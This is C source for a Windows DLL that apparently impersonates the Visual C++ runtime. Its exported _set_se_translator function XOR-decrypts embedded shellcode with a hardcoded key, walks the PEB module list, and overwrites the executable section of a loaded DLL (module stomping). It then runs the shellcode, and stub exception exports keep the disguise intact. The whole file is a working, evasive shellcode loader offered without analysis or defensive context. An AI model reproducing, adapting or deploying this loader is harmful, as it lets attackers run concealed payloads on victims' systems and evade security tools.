#include <windows.h>

typedef struct _MY_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    WCHAR *Buffer;
} MY_UNICODE_STRING;

typedef struct _MY_PEB_LDR_DATA {
    BYTE Reserved1[8];
    PVOID Reserved2[3];
    LIST_ENTRY InMemoryOrderModuleList;
} MY_PEB_LDR_DATA;

typedef struct _MY_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    MY_UNICODE_STRING FullDllName;
    MY_UNICODE_STRING BaseDllName;
} MY_LDR_DATA_TABLE_ENTRY;

typedef struct _MY_PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    MY_PEB_LDR_DATA *Ldr;
} MY_PEB;

extern unsigned char _binary_enc_shellcode_bin_start[];
extern unsigned char _binary_enc_shellcode_bin_end[];

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    return TRUE;
}

void *memset(void *dest, int val, size_t count)
{
    unsigned char *p = (unsigned char *)dest;
    while (count--)
        *p++ = (unsigned char)val;
    return dest;
}

void *memcpy(void *dest, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    while (count--)
        *d++ = *s++;
    return dest;
}

void *memmove(void *dest, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dest;
    const unsigned char *s = (const unsigned char *)src;
    if (d < s) {
        while (count--)
            *d++ = *s++;
    } else if (d > s) {
        d += count;
        s += count;
        while (count--)
            *(--d) = *(--s);
    }
    return dest;
}

void *memchr(const void *ptr, int val, size_t count)
{
    const unsigned char *p = (const unsigned char *)ptr;
    while (count--) {
        if (*p == (unsigned char)val)
            return (void *)p;
        p++;
    }
    return (void *)0;
}

int memcmp(const void *s1, const void *s2, size_t count)
{
    const unsigned char *a = (const unsigned char *)s1;
    const unsigned char *b = (const unsigned char *)s2;
    while (count--) {
        if (*a != *b)
            return *a - *b;
        a++;
        b++;
    }
    return 0;
}

static int w2l_a(const WCHAR *src, char *dst, int max)
{
    int i = 0;
    while (src[i] && i < max - 1) {
        WCHAR c = src[i];
        if (c >= 'A' && c <= 'Z')
            c += 32;
        dst[i] = (char)c;
        i++;
    }
    dst[i] = 0;
    return i;
}

static int str_eq(const char *a, const char *b)
{
    while (*a && *b) {
        if (*a != *b) return 0;
        a++; b++;
    }
    return *a == *b;
}

static int is_excluded(const char *name)
{
    const char *excluded[] = {
        "advapi32.dll",
        "api-ms-win-crt-math-l1-1-0.dll",
        "api-ms-win-crt-stdio-l1-1-0.dll",
        "bcryptprimitives.dll",
        "iphlpapi.dll",
        "kernel32.dll",
        "kernelbase.dll",
        "mscoree.dll",
        "ntdll.dll",
        "ole32.dll",
        "rpcrt4.dll",
        "shlwapi.dll",
        "user32.dll",
        "wininet.dll",
        "vcruntime140.dll",
        "vcruntime140_1.dll",
        "msvcp140.dll",
        "ucrtbase.dll",
        "msvcp_win.dll",
        "combase.dll",
        "gdi32.dll",
        "gdi32full.dll",
        "win32u.dll",
        "sechost.dll",
        "msvcrt.dll",
        (void *)0
    };
    int i;
    for (i = 0; excluded[i]; i++) {
        if (str_eq(name, excluded[i]))
            return 1;
    }
    return 0;
}

typedef struct _PEB_LDR_DATA2 {
    BYTE Reserved1[8];
    PVOID Reserved2[3];
    LIST_ENTRY InMemoryOrderModuleList;
} PEB_LDR_DATA2;

typedef struct _LDR_DATA_TABLE_ENTRY2 {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    MY_UNICODE_STRING FullDllName;
    MY_UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY2;

static int triggered = 0;

void *_set_se_translator(void *translator)
{
    if (triggered)
        return (void *)0;
    triggered = 1;

    unsigned char *enc_sc = _binary_enc_shellcode_bin_start;
    unsigned int sc_len = (unsigned int)(_binary_enc_shellcode_bin_end - _binary_enc_shellcode_bin_start);
    unsigned char xor_key[] = "Gdb1p_dnbp1DD@#";
    unsigned int xor_key_len = 15;

    unsigned char dec_buf[2048];
    unsigned int i;
    for (i = 0; i < sc_len; i++)
        dec_buf[i] = enc_sc[i] ^ xor_key[i % xor_key_len];

    MY_PEB *peb;
    peb = (MY_PEB *)__readgsqword(0x60);

    MY_PEB_LDR_DATA *ldr = peb->Ldr;
    LIST_ENTRY *head = &ldr->InMemoryOrderModuleList;
    LIST_ENTRY *entry = head->Flink;

    while (entry != head) {
        MY_LDR_DATA_TABLE_ENTRY *mod = (MY_LDR_DATA_TABLE_ENTRY *)((BYTE *)entry - sizeof(LIST_ENTRY));

        if (mod->DllBase && mod->BaseDllName.Buffer && mod->BaseDllName.Length > 0) {
            char name_ascii[256];
            w2l_a(mod->BaseDllName.Buffer, name_ascii, 256);

            if (!is_excluded(name_ascii)) {
                unsigned char *base = (unsigned char *)mod->DllBase;
                IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;

                if (dos->e_magic == 0x5A4D) {
                    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
                    IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);
                    int j;

                    for (j = 0; j < nt->FileHeader.NumberOfSections; j++) {
                        if (sec[j].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                            DWORD sec_size = sec[j].Misc.VirtualSize;

                            if (sec_size >= sc_len) {
                                unsigned char *target = base + sec[j].VirtualAddress;
                                DWORD old_protect;

                                VirtualProtect(target, sc_len, PAGE_READWRITE, &old_protect);
                                memcpy(target, dec_buf, sc_len);
                                VirtualProtect(target, sc_len, old_protect, &old_protect);

                                memset(dec_buf, 0, sc_len);

                                void (*exec)(void) = (void (*)(void))target;
                                exec();

                                return (void *)0;
                            }
                        }
                    }
                }
            }
        }
        entry = entry->Flink;
    }

    memset(dec_buf, 0, sc_len);
    return (void *)0;
}

EXCEPTION_DISPOSITION __C_specific_handler(
    struct _EXCEPTION_RECORD *ExceptionRecord,
    void *EstablisherFrame,
    struct _CONTEXT *ContextRecord,
    struct _DISPATCHER_CONTEXT *DispatcherContext)
{
    return ExceptionContinueSearch;
}

void *__current_exception(void) { return (void *)0; }
void *__current_exception_context(void) { return (void *)0; }
void *__CxxFrameHandler3(void) { return (void *)0; }
void __std_exception_copy(void) { return; }
void __std_exception_destroy(void) { return; }
void _CxxThrowException(void) { return; }
void *__uncaught_exceptions(void) { return (void *)0; }
void *__uncaught_exception(void) { return (void *)0; }
void __std_terminate(void) { return; }
void _purecall(void) { return; }
void *__AdjustPointer(void) { return (void *)0; }
void __std_type_info_destroy_list(void) { return; }
void __processing_throw(void) { return; }